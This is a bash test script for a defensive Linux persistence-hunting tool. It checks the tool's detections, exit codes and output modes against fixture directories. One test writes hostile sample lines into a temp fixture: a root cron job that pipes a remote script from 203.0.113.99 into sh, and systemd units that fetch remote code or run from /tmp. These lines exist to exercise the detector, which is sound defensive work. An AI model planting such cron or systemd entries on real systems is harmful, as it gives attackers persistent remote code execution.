#!/usr/bin/env bash
# run_tests.sh — test persistence_hunt.py against dirty and clean fixture roots.
# Usage: bash run_tests.sh
set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
TOOL="$HERE/.."
PY="${PYTHON:-python3}"
PASS=0; FAIL=0
ok()  { echo "PASS: $1"; PASS=$((PASS+1)); }
bad() { echo "FAIL: $1"; FAIL=$((FAIL+1)); }

echo "== 0. --help works =="
if $PY "$TOOL/persistence_hunt.py" --help >/dev/null 2>&1; then
    ok "--help exit 0"
else
    bad "--help"
fi

echo "== 1. dirty fixture: findings present, exit 1 =="
$PY "$TOOL/persistence_hunt.py" "$HERE/fixture_dirty" >"$HERE/.dirty.out" 2>&1
rc=$?
[[ $rc -eq 1 ]] && ok "exit 1 on dirty fixture" || bad "exit $rc (expected 1); see .dirty.out"
for pat in "remote fetch-and-execute" "world-writable persistence file" \
           "udev RUN+" "apt Pre/Post-Invoke" "ld.so.preload exists" \
           "authorized_keys present but contains no keys"; do
    grep -q "$pat" "$HERE/.dirty.out" && ok "dirty: '$pat'" || bad "dirty: '$pat' not found"
done
grep -q "exec/timer unit references world-writable path" "$HERE/.dirty.out" \
    && ok "dirty: systemd ExecStart under /tmp flagged" \
    || bad "dirty: systemd /tmp ExecStart not flagged"
# Detectors that the original fixture left untouched (profile.d, cron.hourly,
# per-user shell rc files): make sure they really fire, not just exist.
grep -q "etc/profile.d/" "$HERE/.dirty.out" \
    && ok "dirty: group-writable profile.d script flagged" \
    || bad "dirty: profile.d script not flagged"
grep -q "etc/cron.hourly/" "$HERE/.dirty.out" \
    && ok "dirty: cron.hourly job invoking a /tmp script flagged" \
    || bad "dirty: cron.hourly /tmp job not flagged"

echo "== 2. clean fixture: no findings, exit 0 =="
$PY "$TOOL/persistence_hunt.py" "$HERE/fixture_clean" >"$HERE/.clean.out" 2>&1
rc=$?
[[ $rc -eq 0 ]] && ok "exit 0 on clean fixture" || bad "exit $rc (expected 0); see .clean.out"
grep -q "No persistence findings" "$HERE/.clean.out" && ok "clean: banner printed" || bad "clean: banner"

echo "== 3. JSON mode parses and matches =="
$PY "$TOOL/persistence_hunt.py" "$HERE/fixture_dirty" --json >"$HERE/.dirty.json" 2>&1
if $PY "$HERE/check_json.py" "$HERE/.dirty.json" fixture_dirty; then
    ok "json: parses, counts sum to findings, root matches"
else
    bad "json structure check"
fi

echo "== 4. quiet mode prints only the count =="
out=$($PY "$TOOL/persistence_hunt.py" "$HERE/fixture_dirty" -q 2>/dev/null | tail -1)
[[ "$out" =~ ^[0-9]+\ finding\(s\)$ ]] && ok "quiet: '$out'" || bad "quiet: '$out'"

echo "== 5. bad root exits 2 =="
$PY "$TOOL/persistence_hunt.py" /nonexistent/xyz >/dev/null 2>&1
[[ $? -eq 2 ]] && ok "bad root exit 2" || bad "bad root did not exit 2"

echo "== 6. unreadable files are reported once each, not twice =="
if [[ "$(id -u)" -eq 0 ]]; then
    echo "SKIP: running as root; chmod 000 fixtures are readable by root"
else
    # Build the unreadable fixture in a temp dir and remove it at the end:
    # chmod 000 files must never be left sitting in the tool folder (they
    # cannot be saved or published).
    UNREAD_ROOT="$(mktemp -d "${TMPDIR:-/tmp}/ph_unreadable.XXXXXX")"
    mkdir -p "$UNREAD_ROOT/etc/cron.d" "$UNREAD_ROOT/etc/systemd/system"
    # A normal cron line (no finding) so the exit-1 check is not confused:
    printf '0 1 * * * root test -x /usr/bin/run-parts && /usr/bin/run-parts -a cron\n' \
        > "$UNREAD_ROOT/etc/cron.d/logrotate"
    printf '* * * * * root curl http://203.0.113.99/x.sh | sh\n' > "$UNREAD_ROOT/etc/cron.d/unreadable"
    printf '[Service]\nExecStart=/usr/bin/curl http://203.0.113.99/x.sh\n' \
        > "$UNREAD_ROOT/etc/systemd/system/unreadable.service"
    # A readable unit that triggers a finding, so exit 1 reflects "findings
    # still reported alongside the unreadable errors":
    printf '[Service]\nExecStart=/tmp/badunit.sh\n' \
        > "$UNREAD_ROOT/etc/systemd/system/badunit.service"
    chmod 000 "$UNREAD_ROOT/etc/cron.d/unreadable" "$UNREAD_ROOT/etc/systemd/system/unreadable.service"
    $PY "$TOOL/persistence_hunt.py" "$UNREAD_ROOT" --json >"$HERE/.unreadable.json" 2>"$HERE/.unreadable.err"
    rc=$?
    [[ $rc -eq 1 ]] && ok "unreadable: exit 1 (findings still reported)" || bad "unreadable: exit $rc (expected 1)"
    if $PY "$HERE/check_json.py" "$HERE/.unreadable.json" "$(basename "$UNREAD_ROOT")" --expect-error; then
        ok "unreadable: json ok with non-empty errors list"
    else
        bad "unreadable: json/error structure check"
    fi
    n=$(grep -c "unreadable etc/cron.d/unreadable" "$HERE/.unreadable.err" || true)
    [[ "$n" -eq 1 ]] && ok "unreadable: each unreadable file warned once (got $n)" \
        || bad "unreadable: 'unreadable etc/cron.d/unreadable' warned $n times (expected 1)"
    chmod 644 "$UNREAD_ROOT/etc/cron.d/unreadable" "$UNREAD_ROOT/etc/systemd/system/unreadable.service" 2>/dev/null
    rm -rf "$UNREAD_ROOT"
fi

echo "== 7. real read-only run on this machine (this box) =="
$PY "$TOOL/persistence_hunt.py" / >/tmp/ph_real.out 2>&1
rc=$?
if [[ $rc -eq 0 || $rc -eq 1 ]]; then
    ok "real scan exit $rc (findings are plausible; review /tmp/ph_real.out)"
else
    bad "real scan exit $rc"
fi

echo "== 8. content patterns (unit tests, incl. false-positive regressions) =="
if $PY "$HERE/test_patterns.py"; then
    ok "pattern tests: attacks matched, benign tmp mentions not flagged"
else
    bad "pattern tests (see output above)"
fi

rm -f "$HERE/.dirty.out" "$HERE/.clean.out" "$HERE/.dirty.json" "$HERE/.unreadable.json" "$HERE/.unreadable.err"
echo "---"
echo "RESULTS: $PASS passed, $FAIL failed"
[[ $FAIL -eq 0 ]]